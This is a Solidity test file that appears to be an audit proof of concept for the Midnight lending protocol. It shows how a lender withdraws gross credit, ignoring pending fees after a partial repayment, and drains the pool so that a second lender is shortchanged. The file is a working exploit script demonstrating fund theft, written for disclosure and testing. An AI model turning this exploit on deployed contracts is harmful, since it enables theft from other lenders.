// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {IMidnight, Market, Offer, CollateralParams} from "../src/interfaces/IMidnight.sol";

contract FeeTheftPOC is BaseTest {

    Market internal market;
    bytes32 internal id;

    function setUp() public override {
        super.setUp();

        market.loanToken = address(loanToken);
        market.maturity = vm.getBlockTimestamp() + 10 * 365 days;
        
        uint256 lltv = 0.77e18;
        uint256 maxLifVal = maxLif(lltv, 0.25e18);

        market.collateralParams.push(CollateralParams({
            token: address(collateralToken1),
            lltv: lltv,
            maxLif: maxLifVal,
            oracle: address(oracle1)
        }));
        market.collateralParams = sortCollateralParams(market.collateralParams);
        market.rcfThreshold = 0;

        id = midnight.touchMarket(market);
        
        vm.prank(midnight.feeSetter());
        midnight.setMarketContinuousFee(id, uint32(uint256(0.01e18) / uint256(365 days))); // 1% per year
    }

    function testCritical_lenderStealsFees() public {
        address lenderA = makeAddr("lenderA");
        address lenderB = makeAddr("lenderB");
        address borrower = makeAddr("borrower");

        uint256 unitsPerLender = 100e18;

        deal(address(loanToken), lenderA, unitsPerLender);
        deal(address(loanToken), lenderB, unitsPerLender);
        
        vm.startPrank(lenderA);
        loanToken.approve(address(midnight), type(uint256).max);
        midnight.setIsAuthorized(address(dummyRatifier), true, lenderA);
        vm.stopPrank();

        vm.startPrank(lenderB);
        loanToken.approve(address(midnight), type(uint256).max);
        midnight.setIsAuthorized(address(dummyRatifier), true, lenderB);
        vm.stopPrank();

        collateralize(market, borrower, 200e18);

        vm.prank(borrower);
        Offer memory offer;
        offer.market = market;
        offer.buy = true;
        offer.maker = lenderA;
        offer.ratifier = address(dummyRatifier);
        offer.tick = MAX_TICK;
        offer.maxUnits = uint128(unitsPerLender);
        offer.expiry = type(uint32).max;
        midnight.take(offer, hex"", unitsPerLender, borrower, borrower, address(0), hex"");

        vm.prank(borrower);
        offer.maker = lenderB;
        midnight.take(offer, hex"", unitsPerLender, borrower, borrower, address(0), hex"");

        // Warp 10 years to maturity (10% fee total)
        vm.warp(market.maturity);

        // Check positions before repayment
        (uint128 creditA, uint128 pendingFeeA,) = midnight.updatePositionView(market, id, lenderA);
        emit log_named_uint("Lender A Net Value", creditA - pendingFeeA);
        emit log_named_uint("Lender A Gross Credit", creditA);

        // Borrower repays only 100 (Enough for one lender's gross or both lenders' net)
        deal(address(loanToken), borrower, 100e18);
        vm.startPrank(borrower);
        loanToken.approve(address(midnight), type(uint256).max);
        midnight.repay(market, 100e18, borrower, address(0), hex"");
        vm.stopPrank();

        uint256 withdrawableBefore = midnight.withdrawable(id);
        emit log_named_uint("Withdrawable Pool", withdrawableBefore);

        // Lender A withdraws their FULL GROSS credit (100)
        vm.prank(lenderA);
        midnight.withdraw(market, creditA, lenderA, lenderA);

        uint256 withdrawableAfter = midnight.withdrawable(id);
        emit log_named_uint("Withdrawable Pool after Lender A", withdrawableAfter);

        // Lender B (who is owed tokens) now finds the pool empty!
        (uint128 creditB, uint128 pendingFeeB,) = midnight.updatePositionView(market, id, lenderB);
        uint256 netB = creditB - pendingFeeB;
        emit log_named_uint("Lender B Net Owed", netB);
        
        if (withdrawableAfter < netB) {
            emit log_string("CRITICAL: Lender B is SHORCHANGED. Lender A stole the pool funds.");
            emit log_named_uint("Lender B shortfall", netB - withdrawableAfter);
        }
        
        assertEq(withdrawableAfter, 0, "Pool should be empty");
        assertGt(netB, withdrawableAfter, "Lender B should be shortchanged");
    }
}
